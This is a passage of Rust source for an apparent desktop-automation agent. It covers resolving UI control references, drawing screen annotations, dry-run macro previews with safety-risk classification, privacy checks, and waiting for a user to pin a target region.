        if let Some((_, mask)) = ring.accumulated_tile_mask_since(pf_ring_seq) {
            if crate::vision_ring::tile_mask_count(&mask) > 0 {
                if let Some(meta) = ring.latest_meta() {
                    let filtered = crate::vision_ring::filter_tile_mask_by_roi_scaled(
                        &mask,
                        meta.width,
                        meta.height,
                        meta.origin_x,
                        meta.origin_y,
                        meta.scale,
                        pf_rect,
                    );
                    if crate::vision_ring::tile_mask_count(&filtered) > 0 {
                        return false;
                    }
                } else {
                    return false;
                }
            }
        }
    }
    true
}

/// The control called `wanted`: the first with exactly that name, else the only one whose name
/// contains it. Two that merely contain it is a question, not an answer.
pub(crate) fn named_control<'a>(names: impl Iterator<Item = &'a str>, wanted: &str) -> Option<usize> {
    let wanted = wanted.trim().to_lowercase();
    let mut holding = Vec::new();
    for (i, name) in names.enumerate() {
        let name = name.trim().to_lowercase();
        if name == wanted {
            return Some(i);
        }
        if wanted.chars().count() >= 3 && name.contains(&wanted) {
            holding.push(i);
        }
    }
    (holding.len() == 1).then(|| holding[0])
}

pub(crate) fn resolve_target_ref_rect(st: &AppState, tref: &str) -> Option<[i32; 4]> {
    resolve_target_ref_rect_inner(st, tref)
}

/// Resolves `#N` inside the owning client's scope so concurrent sessions cannot
/// read each other's label tables or fall back to an empty shared store.
#[allow(dead_code)]
pub(crate) fn resolve_target_ref_rect_in(
    st: &AppState,
    client: &std::sync::Arc<crate::client::Client>,
    tref: &str,
) -> Option<[i32; 4]> {
    crate::client::CURRENT.sync_scope(client.clone(), || resolve_target_ref_rect(st, tref))
}

fn resolve_target_ref_rect_inner(st: &AppState, tref: &str) -> Option<[i32; 4]> {
    let tref = tref.trim();
    if tref.is_empty() {
        return None;
    }
    #[cfg(target_os = "macos")]
    {
        let (labels, age) = st.worker.labels_snapshot_with_age();
        if age <= std::time::Duration::from_secs(15) {
            if let Some(num_str) = tref.strip_prefix('#') {
                if let Ok(idx) = num_str.parse::<usize>() {
                    if let Some(lbl) = labels.get(idx) {
                        return lbl.shown_rect();
                    }
                }
            }
            let name_q = tref
                .strip_prefix("ax:")
                .or_else(|| tref.strip_prefix("AX:"))
                .unwrap_or(tref)
                .trim();
            if !name_q.is_empty() && !tref.to_ascii_lowercase().starts_with("ocr:") {
                if let Some(i) = named_control(labels.iter().map(|l| if l.name.is_empty() { l.kind.as_str() } else { l.name.as_str() }), name_q) {
                    return labels[i].shown_rect();
                }
            }
        }
        if let Some(q) = tref
            .strip_prefix("ocr:")
            .or_else(|| tref.strip_prefix("OCR:"))
            .map(str::trim)
            .filter(|s| !s.is_empty())
        {
            if let Some((_text, r)) = crate::mac::look::find_cached_ocr_box_by_text(q) {
                return Some(r);
            }
        }
    }
    #[cfg(windows)]
    {
        if let Some([cx, cy]) = resolve_macro_click_target_ref_mac_or_cross(st, tref) {
            // `[W28-02]` Prefer real UIA bounding rect on Windows when element is queryable at (cx, cy).
            if let Ok(r) = crate::uia::element_rect_at_point(cx, cy) {
                if r.right > r.left && r.bottom > r.top {
                    return Some([r.left, r.top, r.right - r.left, r.bottom - r.top]);
                }
            }
            return Some([cx - 24, cy - 14, 48, 28]);
        }
        return None;
    }
    #[cfg(not(windows))]
    {
        if let Some([cx, cy]) = resolve_macro_click_target_ref_mac_or_cross(st, tref) {
            return Some([cx - 24, cy - 14, 48, 28]);
        }
        None
    }
}

fn is_unplaced_note(s: &BatchAnnotationShape) -> bool {
    matches!(s.kind.as_str(), "callout" | "text") && !s.has_explicit_xy && s.target_ref.is_none()
}

/// A note with no place goes where the owner is looking, not the top left corner.
/// Several stack downwards.
fn place_notes(shapes: &mut [BatchAnnotationShape], focus: Option<(f64, f64)>) {
    let Some((x, y)) = focus else { return };
    for (row, s) in shapes.iter_mut().filter(|s| is_unplaced_note(s)).enumerate() {
        (s.x, s.y) = (x, y + row as f64 * 72.0);
    }
}

/// A picture asked for by size is scaled to the screen it goes on, so it can be
/// drawn in any units. Its middle goes at the point given, else where the owner
/// is looking, and all of it stays on that screen.
fn fit_pictures(shapes: &mut [BatchAnnotationShape], screens: &[[f64; 4]], focus: Option<(f64, f64)>) {
    for s in shapes.iter_mut().filter(|s| s.kind == "draw") {
        let share = match s.size.as_deref() {
            Some("small") => 0.2,
            Some("medium") => 0.35,
            Some("large") => 0.6,
            Some("full" | "huge") => 0.85,
            _ => continue,
        };
        let at = s.asked_at.or(focus);
        let holds = |&&[left, top, w, h]: &&[f64; 4]| at.is_some_and(|(x, y)| x >= left && x < left + w && y >= top && y < top + h);
        let Some(&[left, top, w, h]) = screens.iter().find(holds).or_else(|| screens.first()) else { continue };
        let side = share * w.min(h);
        let (x, y) = at.unwrap_or((left + w / 2.0, top + h / 2.0));
        let half = side / 2.0;
        let centre = (x.clamp(left + half, left + w - half), y.clamp(top + half, top + h - half));
        if let Some(strokes) = s.strokes.as_mut() {
            [s.x, s.y, s.w, s.h] = crate::ink::fit(strokes, [s.x, s.y, s.w, s.h], centre, side);
        }
    }
}

/// Each screen as left, top, width, height of the part windows may use. The main one first.
fn owner_screens() -> Vec<[f64; 4]> {
    #[cfg(target_os = "macos")]
    {
        crate::mac::sys::displays()
            .iter()
            .map(|d| [f64::from(d.work.left), f64::from(d.work.top), f64::from(d.work.w()), f64::from(d.work.h())])
            .collect()
    }
    #[cfg(not(target_os = "macos"))]
    Vec::new()
}

/// A little above the middle of the window being worked in, else the pointer.
fn owner_focus() -> Option<(f64, f64)> {
    #[cfg(target_os = "macos")]
    {
        match crate::mac::sys::focused_window_light() {
            Some(w) if w.rect.w() > 0 && w.rect.h() > 0 => Some((
                f64::from(w.rect.left) + f64::from(w.rect.w()) * 0.5,
                f64::from(w.rect.top) + f64::from(w.rect.h()) * 0.35,
            )),
            _ => {
                let (x, y) = crate::mac::sys::cursor();
                Some((f64::from(x), f64::from(y)))
            }
        }
    }
    #[cfg(not(target_os = "macos"))]
    None
}

fn current_focused_window_anchor() -> Option<(u32, [i32; 2])> {
    #[cfg(target_os = "macos")]
    {
        crate::mac::sys::focused_window_light()
            .map(|fw| (fw.id, [fw.rect.left, fw.rect.top]))
    }
    #[cfg(windows)]
    {
        use windows::Win32::Foundation::RECT;
        use windows::Win32::UI::WindowsAndMessaging::{GetForegroundWindow, GetWindowRect};
        unsafe {
            let hwnd = GetForegroundWindow();
            if hwnd.0.is_null() {
                return None;
            }
            let mut r = RECT::default();
            if GetWindowRect(hwnd, &mut r).is_ok() {
                return Some((hwnd.0 as usize as u32, [r.left, r.top]));
            }
        }
        None
    }
    #[cfg(not(any(target_os = "macos", windows)))]
    {
        None
    }
}

/// Long enough to read, without leaving words sitting there.
fn reading_time(chars: u64) -> u64 {
    if chars == 0 { 5_000 } else { (2_500 + chars.saturating_mul(60)).clamp(4_000, 60_000) }
}

/// How long a mark stays, as the model asked. 0 keeps it up until it is cleared.
fn mark_lifetime(asked: u64) -> u64 {
    if asked == 0 { 0 } else { asked.clamp(500, 600_000) }
}

pub(crate) fn run_batch_annotate(st: &AppState, a: &Value) -> Result<String, String> {
    if parse_batch_annotation_shapes(a)?.iter().any(|s| s.kind == "draw") {
        return Err("Drawing on the screen needs the Pilot app".into());
    }
    resolve_annotations(st,a,|s|dispatch_single_annotation(st,s),|tag|{
        let _=run_batch_annotate_clear(st,&json!({"tag":tag}));
    })
}

#[cfg(target_os="macos")]
async fn display_annotations(st:&Arc<AppState>,a:&Value)->Result<String,String>{
    // A mark can ask for a control by name without a Snapshot first. An #id is only good for the
    // Snapshot it came from, so those are never looked up in a newer read.
    let by_name=|t:&str|{let t=t.trim();!t.is_empty()&&!t.starts_with('#')&&!t.to_ascii_lowercase().starts_with("ocr:")};
    let unread=a["shapes"].as_array().into_iter().flatten().filter_map(|s|s["target_ref"].as_str()).any(|t|by_name(t)&&resolve_target_ref_rect(st,t).is_none());
    if unread{let _=Box::pin(crate::tools::call(st,"Snapshot",json!({"use_vision":false}))).await;}
    let see=crate::pilot::sight::wanted("Batch",a);
    let (st,a)=(st.clone(),a.clone());
    let (answer,mut marks,frames)=crate::pilot::guides::inspect(move||{
        let mut marks=Vec::new();
        let mut frames=Vec::new();
        let answer=resolve_annotations(&st,&a,|s|{
            let mut frame=json!(mac_annotation(s));
            if let Some(strokes)=&s.strokes{frame["strokes"]=strokes.clone();}
            if let Some(size)=&s.size{frame["size"]=json!(size);}
            frames.push(frame)
        },|tag|marks.push(json!({"shape":"clear","clear_tag":tag})))?;
        Ok((answer,marks,frames))
    }).await?;
    if frames.is_empty() || serde_json::from_str::<Value>(&answer).ok().is_none_or(|v|v["resolved_shapes"].as_array().is_none_or(|list|list.len()!=frames.len())){
        let missing:Vec<String>=serde_json::from_str::<Value>(&answer).ok().and_then(|v|v["resolved_shapes"].as_array().map(|list|list.iter().filter(|s|s["skipped_unanchored"]==true).filter_map(|s|s["target_ref"].as_str().map(|t|format!("\"{t}\""))).collect())).unwrap_or_default();
        return Err(format!("Nothing was drawn: {} is not on the screen as one control. Take a Snapshot and use its #id or full name, or give coordinates.",missing.join(", ")));
    }
    marks.extend(frames);
    if see{
        if let Some((area,settle))=crate::pilot::guides::paint_to_see(marks).await?{
            tokio::time::sleep(settle).await;
            crate::pilot::sight::acted(area.padded(24.0));
        }
    }else{
        crate::pilot::guides::paint(marks).await?;
    }
    Ok(answer)
}
fn resolve_annotations(st:&AppState,a:&Value,mut display:impl FnMut(&BatchAnnotationShape),mut clear:impl FnMut(&str))->Result<String,String>{
    if let Some(app) = crate::privacy::global().check_frontmost_sensitive() {
        return Err(crate::privacy::PrivacyGuard::redact_message(
            &app,
            "Batch annotate",
        ));
    }
    let mut shapes = parse_batch_annotation_shapes(a)?;
    let replace = a.get("replace").and_then(|v| v.as_bool()).unwrap_or(false);
    let mut tags: Vec<String> = Vec::new();
    for s in &shapes {
        if !tags.contains(&s.tag) {
            tags.push(s.tag.clone());
        }
    }
    if replace {
        for t in &tags {
            clear(t);
        }
    }
    let mut resolved_shapes: Vec<Value> = Vec::with_capacity(shapes.len());
    let mut rendered_count = 0usize;
    let tracked_anchor = if shapes.iter().any(|s| s.anchor_track) {
        current_focused_window_anchor()
    } else {
        None
    };
    if shapes.iter().any(is_unplaced_note) {
        place_notes(&mut shapes, owner_focus());
    }
    if shapes.iter().any(|s| s.kind == "draw" && s.size.is_some()) {
        fit_pictures(&mut shapes, &owner_screens(), owner_focus());
    }
    for s in &mut shapes {
        let mut anchored = false;
        let mut skipped_unanchored = false;
        if let Some(ref tref) = s.target_ref.clone() {
            if let Some([rx, ry, rw, rh]) = resolve_target_ref_rect(st, tref) {
                anchored = true;
                let cx = rx as f64 + (rw as f64) * 0.5;
                let cy = ry as f64 + (rh as f64) * 0.5;
                if s.kind == "rect" || (cfg!(target_os = "macos") && s.kind == "callout") {
                    s.x = rx as f64;
                    s.y = ry as f64;
                    s.w = (rw as f64).max(16.0);
                    s.h = (rh as f64).max(16.0);
                } else if s.kind == "arrow" {
                    // `[W28-02]` Point arrowhead (x2, y2) AT element center; place tail nearby unless explicit x/y given.
                    s.x2 = cx;
                    s.y2 = cy;
                    if !s.has_explicit_xy {
                        s.x = (cx - 64.0).max(8.0);
                        s.y = (cy - 44.0).max(8.0);
                    }
                    s.w = (rw as f64).max(16.0);
                    s.h = (rh as f64).max(16.0);
                } else {
                    s.x = cx;
                    s.y = cy;
                    s.w = (rw as f64).max(16.0);
                    s.h = (rh as f64).max(16.0);
                    s.radius = ((rw.max(rh) as f64) * 0.5 + 6.0).clamp(16.0, 240.0);
                }
                if s.anchor_track {
                    if let Some((wid, orig)) = tracked_anchor {
                        s.anchor_window_id = Some(wid);
                        s.anchor_origin = Some(orig);
                    }
                }
            } else if !s.has_explicit_xy {
                // `[W28-02]` Unresolved target_ref without explicit x/y: skip phantom (0,0) dispatch.
                skipped_unanchored = true;
            }
        }
        if !skipped_unanchored {
            display(s);
            rendered_count += 1;
        }
        resolved_shapes.push(serde_json::json!({
            "kind": s.kind,
            "tag": s.tag,
            "x": s.x,
            "y": s.y,
            "x2": s.x2,
            "y2": s.y2,
            "w": s.w,
            "h": s.h,
            "radius": s.radius,
            "target_ref": s.target_ref,
            "anchored": anchored,
            "skipped_unanchored": skipped_unanchored,
            "dim_background": s.dim_background,
            "anchor_track": s.anchor_track,
            "anchor_window_id": s.anchor_window_id,
        }));
    }
    let stays = match shapes.iter().map(|s| s.ttl_ms).filter(|&ms| ms > 0).min() {
        Some(soonest) => format!("the first one fades after {} s", soonest.div_ceil(1000)),
        None => "until annotate_clear or the owner presses Stop".to_owned(),
    };
    Ok(serde_json::json!({
        "ok": true,
        "action": "annotate",
        "rendered": rendered_count,
        "stays": stays,
        "note": "On the owner's screen. Screenshot leaves marks out on purpose; see=true returns a picture with them.",
        "tags": tags,
        "resolved_shapes": resolved_shapes,
    })
    .to_string())
}

pub(crate) fn run_batch_annotate_clear(st: &AppState, a: &Value) -> Result<String, String> {
    let tag = a
        .get("tag")
        .and_then(|v| v.as_str())
        .map(str::trim)
        .filter(|s| !s.is_empty());
    #[cfg(target_os = "macos")]
    {
        st.overlay.notify_annotation(crate::mac::overlay::AnnotationSpec {
            shape: "clear".into(),
            x: 0.0,
            y: 0.0,
            w: 0.0,
            h: 0.0,
            x2: 0.0,
            y2: 0.0,
            radius: 0.0,
            text: None,
            color: None,
            ttl_ms: None,
            tag: None,
            clear_tag: tag.map(str::to_string),
            replace_tag: false,
            dim_background: false,
            anchor_track: false,
            anchor_window_id: None,
            anchor_origin: None,
        });
    }
    #[cfg(windows)]
    {
        if let Some(t) = tag {
            st.overlay.clear_annotations_by_tag(t);
        } else {
            st.overlay.clear_annotations();
        }
    }
    #[cfg(not(any(target_os = "macos", windows)))]
    let _ = st;

    Ok(serde_json::json!({
        "ok": true,
        "action": "annotate_clear",
        "cleared": tag.unwrap_or("all"),
    })
    .to_string())
}

fn classify_macro_step_risk(step: &crate::macro_runner::MacroStep) -> Option<&'static str> {
    let front = step.expected_app.as_deref().unwrap_or("");
    match step.tool.as_str() {
        "PowerShell" | "Shell" => step
            .args
            .get("command")
            .and_then(|v| v.as_str())
            .and_then(crate::safety_gate::classify_shell_command),
        "Shortcut" => step
            .args
            .get("shortcut")
            .and_then(|v| v.as_str())
            .and_then(|s| crate::safety_gate::classify_shortcut_action(s, front)),
        "Type" => {
            if step.args.get("press_enter").and_then(|v| v.as_bool()).unwrap_or(false) {
                let lbl = step.target_ref.as_deref().unwrap_or("");
                crate::safety_gate::classify_type_enter_action(lbl, front)
            } else {
                None
            }
        }
        "Browser" => {
            let act = step.args.get("action").and_then(|v| v.as_str()).unwrap_or("");
            let sel = step.args.get("selector").and_then(|v| v.as_str()).unwrap_or("");
            let js = step.args.get("script").and_then(|v| v.as_str());
            crate::safety_gate::classify_browser_action(act, sel, js)
        }
        "Click" => step
            .target_ref
            .as_deref()
            .and_then(crate::safety_gate::classify_ui_action),
        _ => None,
    }
}

/// `[W24-03]` / `[W26-01]` Auditable read-only `dry_run: true` macro pre-flight preview with
/// variable substitution, uniform `"macro_preview"` overlay tag, and `deferred_app_mismatch` handling.
pub(crate) fn preflight_macro_preview(
    st: &AppState,
    macro_def: &crate::macro_runner::CompiledMacro,
    vars: Option<&serde_json::Map<String, Value>>,
) -> Result<Value, String> {
    let sensitive_app = crate::privacy::global().check_frontmost_sensitive();
    let privacy_blocked = sensitive_app.is_some();
    let front_app = crate::voice_intent::current_front_app_name();
    let mut step_reports = Vec::with_capacity(macro_def.steps.len());
    let mut would_abort_on_drift = false;
    let mut preview_rings_rendered = 0usize;

    if !privacy_blocked {
        let _ = run_batch_annotate_clear(st, &serde_json::json!({ "tag": "macro_preview" }));
    }

    for (idx, raw_step) in macro_def.steps.iter().enumerate() {
        let mut step = raw_step.clone();
        if let Some(v) = vars {
            if !v.is_empty() {
                step.args = crate::macro_runner::substitute_macro_vars(&step.args, v);
                if let Some(ref exp) = step.expected_app {
                    if let Value::String(sub) =
                        crate::macro_runner::substitute_macro_vars(&Value::String(exp.clone()), v)
                    {
                        step.expected_app = Some(sub);
                    }
                }
                if let Some(ref tref) = step.target_ref {
                    if let Value::String(sub) =
                        crate::macro_runner::substitute_macro_vars(&Value::String(tref.clone()), v)
                    {
                        step.target_ref = Some(sub);
                    }
                }
            }
        }
        let risk = classify_macro_step_risk(&step);
        let mut resolved_loc: Option<[i32; 2]> = step
            .args
            .get("loc")
            .and_then(|v| v.as_array())
            .and_then(|arr| {
                if arr.len() >= 2 {
                    Some([arr[0].as_i64()? as i32, arr[1].as_i64()? as i32])
                } else {
                    None
                }
            });
        let app_mismatch = step
            .expected_app
            .as_deref()
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(|exp| {
                !front_app
                    .as_deref()
                    .map(|f| crate::voice_intent::expected_app_matches(exp, f))
                    .unwrap_or(false)
            })
            .unwrap_or(false);

        let mut rebind_status = "n/a";
        if step.tool.eq_ignore_ascii_case("Click") {
            if app_mismatch {
                rebind_status = "deferred_app_mismatch";
            } else if let Some(tref) = step
                .target_ref
                .as_deref()
                .map(str::trim)
                .filter(|s| !s.is_empty() && *s != "explicit")
            {
                if let Some([cx, cy]) = resolve_macro_click_target_ref_mac_or_cross(st, tref) {
                    resolved_loc = Some([cx, cy]);
                    rebind_status = "[rebind:hit]";
                } else if step
                    .on_drift
                    .as_deref()
                    .map(|s| s.trim().eq_ignore_ascii_case("abort"))
                    .unwrap_or(false)
                {
                    rebind_status = "on_drift:abort";
                    would_abort_on_drift = true;
                } else {
                    rebind_status = "[rebind:stale_fallback]";
                }
            } else {
                rebind_status = "explicit";
            }
        }
        if let Some([cx, cy]) = resolved_loc {
            if !privacy_blocked && !app_mismatch {
                let lbl = step
                    .target_ref
                    .as_deref()
                    .filter(|s| !s.trim().is_empty())
                    .unwrap_or(step.tool.as_str());
                let ring = BatchAnnotationShape {
                    kind: "circle".into(),
                    x: cx as f64,
                    y: cy as f64,
                    w: 44.0,
                    h: 44.0,
                    x2: cx as f64,
                    y2: cy as f64,
                    radius: 22.0,
                    label: Some(format!("#{} {}", idx + 1, lbl)),
                    color: Some(if risk.is_some() { "#FFD470" } else { "#78EEC4" }.into()),
                    tag: "macro_preview".into(),
                    ttl_ms: 4_000,
                    target_ref: step.target_ref.clone(),
                    has_explicit_xy: true,
                    size: None,
                    asked_at: None,
                    dim_background: false,
                    anchor_track: false,
                    replace_tag: false,
                    anchor_window_id: None,
                    anchor_origin: None,
                    strokes: None,
                };
                dispatch_single_annotation(st, &ring);
                preview_rings_rendered += 1;
            }
        }
        step_reports.push(serde_json::json!({
            "step": idx + 1,
            "tool": step.tool,
            "expected_app": step.expected_app,
            "target_ref": step.target_ref,
            "rebind_status": rebind_status,
            "resolved_loc": resolved_loc,
            "safety_risk": risk,
            "privacy_blocked": privacy_blocked,
        }));
    }

    Ok(serde_json::json!({
        "dry_run": true,
        "macro": macro_def.name,
        "total_steps": macro_def.steps.len(),
        "privacy_blocked": privacy_blocked,
        "sensitive_app": sensitive_app,
        "would_abort_on_drift": would_abort_on_drift,
        "preview_overlay_tag": "macro_preview",
        "preview_ttl_ms": 4000,
        "preview_rings_rendered": preview_rings_rendered,
        "steps": step_reports,
    }))
}

struct BatchSpeedProfileGuard<'a> {
    control: &'a crate::control::AgentControl,
    prev: Option<crate::control::SpeedProfile>,
    applied_gen: u64,
}

impl<'a> Drop for BatchSpeedProfileGuard<'a> {
    fn drop(&mut self) {
        if let Some(p) = self.prev {
            let _ = self.control.restore_speed_profile_if_gen(self.applied_gen, p);
        }
    }
}

/// `[W30-03]` Bidirectional Human-to-Agent Visual Pointing: blocks (abortably) until the user
/// pins a target rect via Companion HUD "Pin Target" or `/ui/control` (`steer_region`), returning
/// exact logical coordinates, center point, user note, structured `[USER POINTER: ...]` tag,
/// and `VisionRing` cropped-preview metadata.
pub(crate) async fn run_batch_wait_annotation(st: &Arc<AppState>, a: &Value) -> Result<String, String> {
    let timeout_ms = a
        .get("timeout_ms")
        .and_then(|v| v.as_u64())
        .unwrap_or(15_000)
        .clamp(100, 60_000);
    let allow_existing = a
        .get("allow_existing")
        .and_then(|v| v.as_bool())
        .unwrap_or(false);
    let format_region = |reg: crate::control::SteerRegion| -> String {
        let [rx, ry, rw, rh] = reg.rect;
        let cx = rx + rw / 2;
        let cy = ry + rh / 2;
        let note_s = reg.note.clone().unwrap_or_default();
        let note_clean = note_s.replace('"', "'");
        let pointer_tag = format!("[USER POINTER: rect=[{rx},{ry},{rw},{rh}] note=\"{note_clean}\"]");
        let preview_meta = crate::vision_ring::global_ring().latest_meta().map(|m| {
            json!({
                "frame_seq": m.seq,
                "scale": m.scale,
                "origin": [m.origin_x, m.origin_y],
                "frame_size": [m.width, m.height],
                "crop_rect": [rx, ry, rw, rh],
                "redacted_windows": m.redacted_windows,
            })
        });
        let payload = json!({
            "status": "pinned",
            "rect": [rx, ry, rw, rh],
            "center": [cx, cy],
            "note": reg.note,
            "set_at_ms": reg.set_at_ms,
            "pointer_tag": pointer_tag,
            "preview_meta": preview_meta,
        });
        serde_json::to_string_pretty(&payload).unwrap_or_else(|_| payload.to_string())
    };

    if allow_existing {
        if let Some(reg) = st.control.active_steer_region() {
            st.control.consume_pin_target_steer();
            return Ok(format_region(reg));
        }
    }

    let initial_set_at = st.control.active_steer_region().map(|r| r.set_at_ms).unwrap_or(0);
    let initial_pin_gen = st.control.current_pin_gen();
    let mut seen_pin_gen = initial_pin_gen;
    let deadline = tokio::time::Instant::now() + Duration::from_millis(timeout_ms);
    loop {
        let cur_pin_gen = st.control.current_pin_gen();
        if let Some(reg) = st.control.active_steer_region() {
            if cur_pin_gen > initial_pin_gen || reg.set_at_ms > initial_set_at {
                st.control.consume_pin_target_steer();
                return Ok(format_region(reg));
            }
        }
        let now = tokio::time::Instant::now();
        if now >= deadline {
            let payload = json!({
                "status": "timeout",
                "timeout_ms": timeout_ms,
                "message": "No human visual annotation pinned before timeout.",
            });
            return Ok(serde_json::to_string_pretty(&payload).unwrap_or_else(|_| payload.to_string()));
        }
        let rem = deadline - now;
        tokio::select! {
            biased;
            abort_msg = crate::interrupt::global().cancelled() => {
                return Err(abort_msg);
            }
            _ = st.control.wait_for_pin_since(seen_pin_gen) => {
                seen_pin_gen = st.control.current_pin_gen();
                if let Some(reg) = st.control.active_steer_region() {
                    if seen_pin_gen > initial_pin_gen || reg.set_at_ms > initial_set_at || allow_existing {
                        st.control.consume_pin_target_steer();
                        return Ok(format_region(reg));
                    }
                }
            }
            _ = tokio::time::sleep(rem.min(Duration::from_millis(100))) => {}
        }
    }
}

/// `[W38-01]` RAII guard that restores the prior `ExecutionMode` on drop (prevents global `dry_run` leak).
struct ExecutionModeGuard<'a> {
    control: &'a crate::control::AgentControl,
    prev: crate::control::ExecutionMode,
}

impl<'a> Drop for ExecutionModeGuard<'a> {
    fn drop(&mut self) {
        self.control.set_execution_mode(self.prev);
    }
}

/// `[W38-01]` Defense-in-depth live_step_queue popper that drops any step tagged `requires_gate: true`
/// so destructive/financial/outbound voice clauses can never silently bypass SafetyGate.
fn pop_safe_live_step(control: &crate::control::AgentControl) -> Option<Value> {
    while let Some(step) = control.pop_live_step() {
        if step.get("requires_gate").and_then(|v| v.as_bool()).unwrap_or(false) {
            let tool = step.get("tool").and_then(|v| v.as_str()).unwrap_or("unknown");
            let reason = step
                .get("safety_reason")
                .and_then(|v| v.as_str())
                .unwrap_or("requires_gate");
            crate::action_journal::global_journal().record_safety_audit(
                tool,
                "live_step_queue",
                reason,
                "[safety:blocked_gated_live_step]",
            );
            continue;
        }
        return Some(step);
    }
    None
}

async fn run_batch_inner(st: &Arc<AppState>, a: &Value) -> Result<String, String> {
    let batch_narrate = a
        .get("narrate")
        .and_then(|v| v.as_bool())
        .unwrap_or_else(|| st.control.batch_narrate());
    // `[FF-01]` / `[W38-01]` Optional per-batch `execution_mode` (`background` | `drive` | `dry_run`) with RAII restore
    let _exec_mode_guard = a
        .get("execution_mode")
        .and_then(|v| v.as_str())
        .map(|em_raw| {
            let prev = st.control.execution_mode();
            let mode = crate::control::ExecutionMode::parse(em_raw);
            st.control.set_execution_mode(mode);
            ExecutionModeGuard {
                control: &st.control,
                prev,
            }
        });
    let _speed_guard = a
        .get("speed_profile")
        .and_then(|v| v.as_str())
        .map(|raw| {
            let prev = st.control.speed_profile();
            st.control.set_speed_profile(crate::control::SpeedProfile::parse(raw));
            let applied_gen = st.control.speed_profile_gen();
            BatchSpeedProfileGuard {
                control: &st.control,
                prev: Some(prev),
                applied_gen,
            }
        });
    crate::interrupt::check_interrupt()?;
    // 0a. Instant Batch Undo / ActionJournal Rewind (`[W15-02]`)
    if a.get("rewind_last").and_then(|v| v.as_bool()).unwrap_or(false) {
        return crate::action_journal::global_journal().rewind_last_native();
    }
    // 0a-2. Local Deterministic Macro Compiler & Replay (`[W17-03]`)
    if let Some(m_action) = a.get("action").and_then(|v| v.as_str()) {
        match m_action.trim().to_ascii_lowercase().as_str() {
            "save_macro" => {
                let name = a.get("name").and_then(|v| v.as_str()).ok_or("save_macro requires 'name'")?;
                let steps = a.get("steps").and_then(|v| v.as_array()).ok_or("save_macro requires 'steps' array")?;
                let compiled = crate::macro_runner::compile_macro(name, steps)?;
                let (storage, path_opt) = crate::macro_runner::save_macro_with_privacy(&st.cfg.dir, &compiled)?;
                let loc = path_opt
                    .map(|p| p.display().to_string())
                    .unwrap_or_else(|| "RAM-only (zero-retention)".to_string());
                return Ok(format!(
                    "Saved deterministic macro '{}' ({} steps, storage={}, secrets redacted) to {}.",
                    compiled.name,
                    compiled.steps.len(),
                    storage,
                    loc
                ));
            }
            "list_macros" => {
                let names = crate::macro_runner::list_macros_any(&st.cfg.dir);
                if names.is_empty() {
                    return Ok("No local macros saved yet.".into());
                }
                return Ok(format!("Saved local macros ({}): {}", names.len(), names.join(", ")));
            }
            "annotate" => {
                #[cfg(target_os="macos")]
                if crate::pilot::guides::desktop(){ return display_annotations(st,a).await; }
                return run_batch_annotate(st, a);
            }
            "annotate_clear" => {
                #[cfg(target_os="macos")]
                if crate::pilot::guides::desktop(){
                    crate::pilot::guides::paint(vec![json!({"shape":"clear","clear_tag":a["tag"]})]).await?;
                    return Ok(json!({"ok":true,"action":"annotate_clear","cleared":a["tag"].as_str().unwrap_or("all")}).to_string())
                }
                return run_batch_annotate_clear(st, a);
            }
            "wait_annotation" => {
                return run_batch_wait_annotation(st, a).await;
            }
            "privacy_audit" => {
                let fmt = a
                    .get("format")
                    .and_then(|v| v.as_str())
                    .unwrap_or("json")
                    .trim()
                    .to_ascii_lowercase();
                if fmt == "markdown" || fmt == "md" {
                    return Ok(crate::privacy::global().format_privacy_audit_markdown());
                }
                let receipt = crate::privacy::global().build_privacy_audit_receipt();
                return Ok(serde_json::to_string_pretty(&receipt).unwrap_or_else(|_| receipt.to_string()));
            }
            "macro_health" => {
                let name = a.get("name").and_then(|v| v.as_str());
                let payload = json!({
                    "ok": true,
                    "action": "macro_health",
                    "health": crate::macro_runner::global_macro_health().snapshot_json(name),
                });
                return Ok(serde_json::to_string_pretty(&payload).unwrap_or_else(|_| payload.to_string()));
            }
            "run_macro" => {
                let name = a.get("name").and_then(|v| v.as_str()).ok_or("run_macro requires 'name'")?;
                let mut macro_def = crate::macro_runner::load_macro_any(&st.cfg.dir, name)?;
                let vars = a.get("vars").and_then(|v| v.as_object());
                let self_heal = a.get("self_heal").and_then(|v| v.as_bool()).unwrap_or(false);
                let allow_roi_fallback = a.get("allow_roi_fallback").and_then(|v| v.as_bool()).unwrap_or(false);
                if a.get("dry_run").and_then(|v| v.as_bool()).unwrap_or(false) {
                    let manifest = preflight_macro_preview(st, &macro_def, vars)?;
                    return Ok(serde_json::to_string_pretty(&manifest).unwrap_or_else(|_| manifest.to_string()));
                }
                crate::macro_runner::global_macro_health().record_run(&macro_def.name);
                let macro_name_for_cb = macro_def.name.clone();
                let ov_gate = st.overlay.clone();
                let st_clone = Arc::clone(st);
                let healed_refs: Arc<std::sync::Mutex<Vec<(usize, String)>>> = Arc::new(std::sync::Mutex::new(Vec::new()));
                let healed_refs_cb = Arc::clone(&healed_refs);
                let step_cursor = Arc::new(std::sync::atomic::AtomicUsize::new(0));
                let step_cursor_cb = Arc::clone(&step_cursor);
                let report = crate::macro_runner::run_macro_with_options(
                    &macro_def,
                    crate::interrupt::global(),
                    crate::safety_gate::global_gate(),
                    vars,
                    Some(crate::vision_ring::global_ring()),
                    move |info| ov_gate.notify_safety_gate(info),
                    move |step| {
                        let st_inner = Arc::clone(&st_clone);
                        let step_owned = step.clone();
                        let healed_cb = Arc::clone(&healed_refs_cb);
                        let step_idx = step_cursor_cb.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
                        let mname = macro_name_for_cb.clone();
                        async move {
                            let tool = step_owned.tool.clone();
                            let prep = prepare_macro_step_args_self_heal_opts(
                                &st_inner,
                                &step_owned,
                                self_heal,
                                allow_roi_fallback,
                            );
                            let (args, rebind_tag, healed_ref) = match prep {
                                Ok(v) => v,
                                Err(err) => {
                                    if err.contains("failed to rebind") {
                                        crate::macro_runner::global_macro_health().record_drift_failure(&mname);
                                    }
                                    return Err(err);
                                }
                            };
                            match rebind_tag {
                                Some("[rebind:hit]") => crate::macro_runner::global_macro_health().record_rebind_hit(&mname),
                                Some("[self_heal:hit]") => crate::macro_runner::global_macro_health().record_self_heal_hit(&mname),
                                Some("[rebind:stale_fallback]") => crate::macro_runner::global_macro_health().record_drift_failure(&mname),
                                _ => {}
                            }
                            if let Some(new_ref) = healed_ref {
                                // `[W34-01]` Never persist transient `roi:...` anchors into macro definitions.
                                if !new_ref.starts_with("roi:") {
                                    if let Ok(mut g) = healed_cb.lock() {
                                        g.push((step_idx, new_ref));
                                    }
                                }
                            }
